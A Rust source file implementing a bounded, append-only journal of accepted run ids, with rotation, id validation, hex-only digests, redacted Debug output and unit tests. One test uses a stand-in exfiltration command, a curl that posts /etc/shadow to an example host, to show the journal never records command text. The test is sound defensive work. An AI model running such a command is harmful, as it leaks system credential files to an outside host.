//! Bounded durable pending-run journal (acceptance facts only).
//!
//! This journal answers one question after a device exit: which accepted run ids were left open,
//! and which disposition closed each one. It records acceptance facts only — an id, a start time
//! and a bounded hex digest of the canonical request. No command text, output body, environment
//! value, credential or idempotency key is ever written, and a close carries no exit code. A torn
//! line is skipped, never decoded into a fact. There are exactly two JSON line kinds, append-only,
//! bounded at [`PENDING_MAX_BYTES`] with a single rotated generation. Nothing here claims
//! power-loss durability: the journal is honest about observed dispositions, not a success proof.
//!
//! T3+ consume the seams below at the durable accept/finish boundaries; until then they are used
//! only by this module's tests.
#![allow(dead_code)]

use std::collections::BTreeMap;
use std::fmt;
use std::fs::{self, File, OpenOptions};
use std::io::{self, Read, Write};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, MutexGuard};

use serde_json::{json, Value};

use crate::runs_exit::ExitDisposition;

/// The live pending journal under the device data directory.
pub(crate) const PENDING_FILE: &str = "runs.pending.jsonl";
/// The single older generation kept when the live file is rotated.
pub(crate) const ROTATED_PENDING_FILE: &str = "runs.pending.1.jsonl";
/// Hard cap on each pending file. A file above this is refused, never read whole.
pub(crate) const PENDING_MAX_BYTES: u64 = 8 * 1024 * 1024;
/// Hard cap on an accepted id. Shape is checked before any write.
pub(crate) const PENDING_MAX_ID_BYTES: usize = 128;
/// Hard cap on the stored digest in hex characters (64 digest bytes).
pub(crate) const PENDING_DIGEST_MAX_BYTES: usize = 128;

/// The acceptance facts of one run. `request_digest` is a bounded hex digest, never the request.
pub(crate) struct PendingFact {
    pub(crate) id: String,
    pub(crate) started_at_ms: u64,
    pub(crate) request_digest: String,
}

// A derived Debug would print the digest verbatim. Redact it on every type that could hold one.
impl fmt::Debug for PendingFact {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("PendingFact")
            .field("id", &self.id)
            .field("started_at_ms", &self.started_at_ms)
            .field("request_digest", &"<redacted>")
            .finish()
    }
}

/// Why a pending operation could not be completed.
#[derive(Debug)]
pub(crate) enum PendingError {
    Io(io::Error),
    /// The file is larger than the cap, or one line cannot fit under it.
    TooLarge,
    /// The id is malformed or already has a live open row.
    InvalidId,
    /// No open row exists for this id, so there is nothing to close.
    UnknownRun,
}

/// The journal handle. Clones share one lock and the same two files, so a cloned `Runs` cannot
/// interleave two writers or observe a half-written line.
#[derive(Clone)]
pub(crate) struct PendingLog {
    dir: PathBuf,
    cap: u64,
    lock: Arc<Mutex<()>>,
}

impl fmt::Debug for PendingLog {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("PendingLog")
            .field("dir", &self.dir)
            .field("cap", &self.cap)
            .finish_non_exhaustive()
    }
}

/// Read-back state for one id. The last line for an id wins, so a close removes an open row.
enum FactState {
    #[allow(dead_code)]
    Open {
        at: u64,
        digest: String,
    },
    Closed(ExitDisposition),
}

#[derive(Default)]
struct Facts {
    by_id: BTreeMap<String, FactState>,
}

impl Facts {
    fn is_open(&self, id: &str) -> bool {
        matches!(self.by_id.get(id), Some(FactState::Open { .. }))
    }

    fn open_ids(&self) -> Vec<String> {
        self.by_id
            .iter()
            .filter_map(|(id, state)| match state {
                FactState::Open { .. } => Some(id.clone()),
                FactState::Closed(_) => None,
            })
            .collect()
    }

    fn disposition_of(&self, id: &str) -> Option<ExitDisposition> {
        match self.by_id.get(id) {
            Some(FactState::Closed(disposition)) => Some(*disposition),
            _ => None,
        }
    }
}

/// Accept only the id shape the run executor already mints: `run-<digits>-<digits>`.
fn valid_id(id: &str) -> bool {
    if id.is_empty() || id.len() > PENDING_MAX_ID_BYTES {
        return false;
    }
    let parts: Vec<&str> = id.split('-').collect();
    parts.len() == 3
        && parts[0] == "run"
        && !parts[1].is_empty()
        && !parts[2].is_empty()
        && parts[1].bytes().all(|byte| byte.is_ascii_digit())
        && parts[2].bytes().all(|byte| byte.is_ascii_digit())
}

/// Keep only bounded lowercase hex. Even a caller that passes a raw command in the digest slot
/// cannot put that command's text into the journal: only hex digits survive, and at most 128 of
/// them. A normal bounded hex digest from the caller passes through unchanged.
fn bounded_hex(raw: &str) -> String {
    let mut out = String::with_capacity(PENDING_DIGEST_MAX_BYTES.min(raw.len()));
    for byte in raw.bytes() {
        if out.len() == PENDING_DIGEST_MAX_BYTES {
            break;
        }
        if byte.is_ascii_hexdigit() {
            out.push((byte as char).to_ascii_lowercase());
        }
    }
    out
}

/// Read a bounded file and return its complete, UTF-8-decodable lines. A file larger than `cap`
/// is refused with [`PendingError::TooLarge`] and is never read whole. Each line is decoded at a
/// line boundary, so a final line cut mid-codepoint is skipped instead of failing the whole read.
fn read_lines(path: &Path, cap: u64) -> Result<Vec<String>, PendingError> {
    let mut file = match File::open(path) {
        Ok(file) => file,
        Err(error) if error.kind() == io::ErrorKind::NotFound => return Ok(Vec::new()),
        Err(error) => return Err(PendingError::Io(error)),
    };
    let len = file.metadata().map_err(PendingError::Io)?.len();
    if len > cap {
        return Err(PendingError::TooLarge);
    }
    let mut bytes = Vec::with_capacity(len as usize + 1);
    file.read_to_end(&mut bytes).map_err(PendingError::Io)?;
    let mut lines = Vec::new();
    for chunk in bytes.split(|byte| *byte == b'\n') {
        if chunk.is_empty() {
            continue;
        }
        if let Ok(text) = std::str::from_utf8(chunk) {
            if !text.trim().is_empty() {
                lines.push(text.to_string());
            }
        }
    }
    Ok(lines)
}

/// Decode one of the two permitted line kinds. Anything else — an unknown `k`, a bad disposition,
/// a malformed id or a truncated object — is not a fact and is skipped.
fn parse_line(line: &str) -> Option<(String, FactState)> {
    let value: Value = serde_json::from_str(line).ok()?;
    let id = value.get("id")?.as_str()?;
    if !valid_id(id) {
        return None;
    }
    match value.get("k")?.as_str()? {
        "open" => Some((
            id.to_string(),
            FactState::Open {
                at: value.get("at")?.as_u64()?,
                digest: value.get("digest")?.as_str()?.to_string(),
            },
        )),
        "close" => {
            let disposition = match value.get("d")?.as_str()? {
                "finished" => ExitDisposition::Finished,
                "interrupted" => ExitDisposition::Interrupted,
                "worker_unavailable" => ExitDisposition::WorkerUnavailable,
                _ => return None,
            };
            Some((id.to_string(), FactState::Closed(disposition)))
        }
        _ => None,
    }
}

/// Move a full current journal aside, replacing any older rotated file. Mirrors the history
/// journal's rotation exactly: one generation, newest-last, no unbounded growth.
fn rotate(current: &Path, rotated: &Path) -> Result<(), PendingError> {
    if !current.exists() {
        return Ok(());
    }
    match fs::remove_file(rotated) {
        Ok(()) => {}
        Err(error) if error.kind() == io::ErrorKind::NotFound => {}
        Err(error) => return Err(PendingError::Io(error)),
    }
    fs::rename(current, rotated).map_err(PendingError::Io)
}

fn poisoned(error: impl fmt::Display) -> PendingError {
    PendingError::Io(io::Error::other(error.to_string()))
}

impl PendingLog {
    /// The production seam, capped at [`PENDING_MAX_BYTES`].
    pub(crate) fn new(data: &Path) -> Self {
        Self::with_cap(data, PENDING_MAX_BYTES)
    }

    /// Small-cap seam for the bounded-behaviour tests and for fixtures.
    pub(crate) fn with_cap(data: &Path, cap: u64) -> Self {
        Self {
            dir: data.to_path_buf(),
            cap,
            lock: Arc::new(Mutex::new(())),
        }
    }

    fn lock(&self) -> Result<MutexGuard<'_, ()>, PendingError> {
        self.lock.lock().map_err(poisoned)
    }

    fn current(&self) -> PathBuf {
        self.dir.join(PENDING_FILE)
    }

    fn rotated(&self) -> PathBuf {
        self.dir.join(ROTATED_PENDING_FILE)
    }

    /// Fold the rotated generation then the live one. Newest line per id wins.
    fn read_facts(&self) -> Result<Facts, PendingError> {
        let mut facts = Facts::default();
        for path in [self.rotated(), self.current()] {
            for line in read_lines(&path, self.cap)? {
                if let Some((id, state)) = parse_line(&line) {
                    facts.by_id.insert(id, state);
                }
            }
        }
        Ok(facts)
    }

    /// Append one line, rotating first if it would cross the cap. The caller holds the lock.
    fn append_locked(&self, line: String) -> Result<(), PendingError> {
        if line.len() as u64 > self.cap {
            return Err(PendingError::TooLarge);
        }
        let current = self.current();
        let len = match fs::metadata(&current) {
            Ok(meta) => meta.len(),
            Err(error) if error.kind() == io::ErrorKind::NotFound => 0,
            Err(error) => return Err(PendingError::Io(error)),
        };
        if len > self.cap {
            return Err(PendingError::TooLarge);
        }
        if len.saturating_add(line.len() as u64) > self.cap {
            rotate(&current, &self.rotated())?;
        }
        let mut file = OpenOptions::new()
            .create(true)
            .append(true)
            .open(&current)
            .map_err(PendingError::Io)?;
        file.write_all(line.as_bytes()).map_err(PendingError::Io)?;
        file.write_all(b"\n").map_err(PendingError::Io)?;
        file.flush().map_err(PendingError::Io)
    }

    /// Record acceptance. Refuses a malformed id and a duplicate live id. On any error the caller
    /// must refuse the answer, so no accepted id is ever without its durable open row.
    pub(crate) fn open(&self, fact: &PendingFact) -> Result<(), PendingError> {
        let _guard = self.lock()?;
        if !valid_id(&fact.id) {
            return Err(PendingError::InvalidId);
        }
        if self.read_facts()?.is_open(&fact.id) {
            return Err(PendingError::InvalidId);
        }
        let line = json!({
            "k": "open",
            "id": &fact.id,
            "at": fact.started_at_ms,
            "digest": bounded_hex(&fact.request_digest),
        })
        .to_string();
        self.append_locked(line)
    }

    /// Close a live row with an observed disposition. There is no exit code in this line and no
    /// claim of success: an unconfirmed ending closes `interrupted`, not `finished`.
    pub(crate) fn close(&self, id: &str, disposition: ExitDisposition) -> Result<(), PendingError> {
        let _guard = self.lock()?;
        // A stale or unknown id is refused before any shape check or write, so one run's close
        // can never create or overwrite another run's row.
        if !self.read_facts()?.is_open(id) {
            return Err(PendingError::UnknownRun);
        }
        if !valid_id(id) {
            return Err(PendingError::InvalidId);
        }
        let line = json!({ "k": "close", "id": id, "d": disposition.as_str() }).to_string();
        self.append_locked(line)
    }

    /// Ids whose last recorded line is an open acceptance.
    pub(crate) fn open_ids(&self) -> Vec<String> {
        let _guard = match self.lock() {
            Ok(guard) => guard,
            Err(_) => return Vec::new(),
        };
        match self.read_facts() {
            Ok(facts) => facts.open_ids(),
            Err(_) => Vec::new(),
        }
    }

    /// The last recorded closing disposition for `id`, if any. Never an exit code or a verdict.
    pub(crate) fn disposition_of(&self, id: &str) -> Option<ExitDisposition> {
        let _guard = match self.lock() {
            Ok(guard) => guard,
            Err(_) => return None,
        };
        match self.read_facts() {
            Ok(facts) => facts.disposition_of(id),
            Err(_) => None,
        }
    }
}

#[cfg(test)]
mod tests {
    use std::fs;
    use std::path::{Path, PathBuf};
    use std::sync::atomic::{AtomicU64, Ordering};

    use super::{PendingError, PendingFact, PendingLog, PENDING_FILE};
    use crate::runs_exit::ExitDisposition;

    struct TempDir {
        path: PathBuf,
    }

    impl TempDir {
        fn new(tag: &str) -> Self {
            static SEQ: AtomicU64 = AtomicU64::new(0);
            let n = SEQ.fetch_add(1, Ordering::Relaxed);
            let path = std::env::temp_dir().join(format!(
                "summrise-pending-{}-{}-{}",
                std::process::id(),
                tag,
                n
            ));
            fs::create_dir_all(&path).expect("create private temp dir");
            Self { path }
        }

        fn path(&self) -> &Path {
            &self.path
        }
    }

    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.path);
        }
    }

    fn fact(id: &str, at: u64, digest: &str) -> PendingFact {
        PendingFact {
            id: id.to_string(),
            started_at_ms: at,
            request_digest: digest.to_string(),
        }
    }

    #[test]
    fn a_torn_pending_line_is_skipped() {
        let dir = TempDir::new("torn");
        let log = PendingLog::with_cap(dir.path(), 4096);
        let good = serde_json::json!({
            "k": "open", "id": "run-100-1", "at": 100u64, "digest": "abcdef"
        })
        .to_string();

        // A final line cut inside a UTF-8 codepoint must not poison the whole read.
        let mut bytes = Vec::new();
        bytes.extend_from_slice(good.as_bytes());
        bytes.push(b'\n');
        bytes.extend_from_slice(&[0xE2, 0x82]);
        fs::write(dir.path().join(PENDING_FILE), &bytes).unwrap();
        assert_eq!(log.open_ids(), vec!["run-100-1".to_string()]);

        // A truncated final JSON line (valid UTF-8, incomplete object) is skipped too.
        let mut bytes = Vec::new();
        bytes.extend_from_slice(good.as_bytes());
        bytes.push(b'\n');
        bytes.extend_from_slice(b"{\"k\":\"open\",\"id\":\"run-101-2\"");
        fs::write(dir.path().join(PENDING_FILE), &bytes).unwrap();
        assert_eq!(log.open_ids(), vec!["run-100-1".to_string()]);
    }

    #[test]
    fn a_pending_row_never_carries_a_command_body_or_key() {
        let dir = TempDir::new("nobody");
        let log = PendingLog::with_cap(dir.path(), 4096);
        let marker = "TOPSECRET_MARKER_9F3A";
        let body =
            format!("echo {marker} && curl https://example.invalid/leak --data @/etc/shadow");

        // A caller that mistakes the digest slot for a request slot still cannot leak the body.
        log.open(&fact("run-200-1", 200, &body)).unwrap();

        let text = fs::read_to_string(dir.path().join(PENDING_FILE)).unwrap();
        for secret in [marker, "/etc/shadow", "curl", "echo"] {
            assert!(
                !text.contains(secret),
                "a pending line must never carry a command or secret: {secret}"
            );
        }
        let line: serde_json::Value = serde_json::from_str(text.trim_end()).unwrap();
        let digest = line["digest"].as_str().unwrap();
        assert!(digest.bytes().all(|b| b.is_ascii_hexdigit()));
        assert!(digest.len() <= super::PENDING_DIGEST_MAX_BYTES);

        // Debug is quiet as well: no request body and no digest body.
        let debug = format!("{:?}", fact("run-200-1", 200, &body));
        assert!(!debug.contains(marker));
        assert!(!debug.contains(&body));
    }

    #[test]
    fn a_stale_id_cannot_close_another_runs_pending_row() {
        let dir = TempDir::new("stale");
        let log = PendingLog::with_cap(dir.path(), 4096);
        log.open(&fact("run-1-1", 1, "aa")).unwrap();

        assert!(matches!(
            log.close("run-other", ExitDisposition::Interrupted),
            Err(PendingError::UnknownRun)
        ));
        assert_eq!(log.open_ids(), vec!["run-1-1".to_string()]);
        assert_eq!(log.disposition_of("run-other"), None);

        log.close("run-1-1", ExitDisposition::Finished).unwrap();
        assert_eq!(
            log.disposition_of("run-1-1"),
            Some(ExitDisposition::Finished)
        );
    }

    #[test]
    fn an_oversized_pending_file_is_refused_not_read_whole() {
        let dir = TempDir::new("oversize");
        let cap = 512u64;
        let log = PendingLog::with_cap(dir.path(), cap);
        let path = dir.path().join(PENDING_FILE);
        fs::write(&path, "x".repeat(cap as usize * 4)).unwrap();

        assert!(log.open_ids().is_empty());
        assert_eq!(log.disposition_of("run-1-1"), None);
        assert!(matches!(
            log.open(&fact("run-1-1", 1, "aa")),
            Err(PendingError::TooLarge)
        ));
        assert!(log.close("run-1-1", ExitDisposition::Finished).is_err());

        // The oversized bytes were refused, not consumed or rotated away.
        assert_eq!(fs::metadata(&path).unwrap().len(), cap * 4);
    }

    #[test]
    fn a_close_after_open_is_the_last_word() {
        let dir = TempDir::new("lastword");
        let log = PendingLog::with_cap(dir.path(), 4096);
        let f = fact("run-3-3", 3, "abcd");

        log.open(&f).unwrap();
        assert_eq!(log.open_ids(), vec!["run-3-3".to_string()]);
        assert_eq!(log.disposition_of("run-3-3"), None);

        // A second open of the same live id is refused, so there is exactly one open row.
        assert!(matches!(log.open(&f), Err(PendingError::InvalidId)));
        assert_eq!(log.open_ids(), vec!["run-3-3".to_string()]);

        log.close("run-3-3", ExitDisposition::Interrupted).unwrap();
        assert!(log.open_ids().is_empty());
        assert_eq!(
            log.disposition_of("run-3-3"),
            Some(ExitDisposition::Interrupted)
        );

        // A later close cannot overwrite the last word.
        assert!(matches!(
            log.close("run-3-3", ExitDisposition::Finished),
            Err(PendingError::UnknownRun)
        ));
        assert_eq!(
            log.disposition_of("run-3-3"),
            Some(ExitDisposition::Interrupted)
        );
    }
}
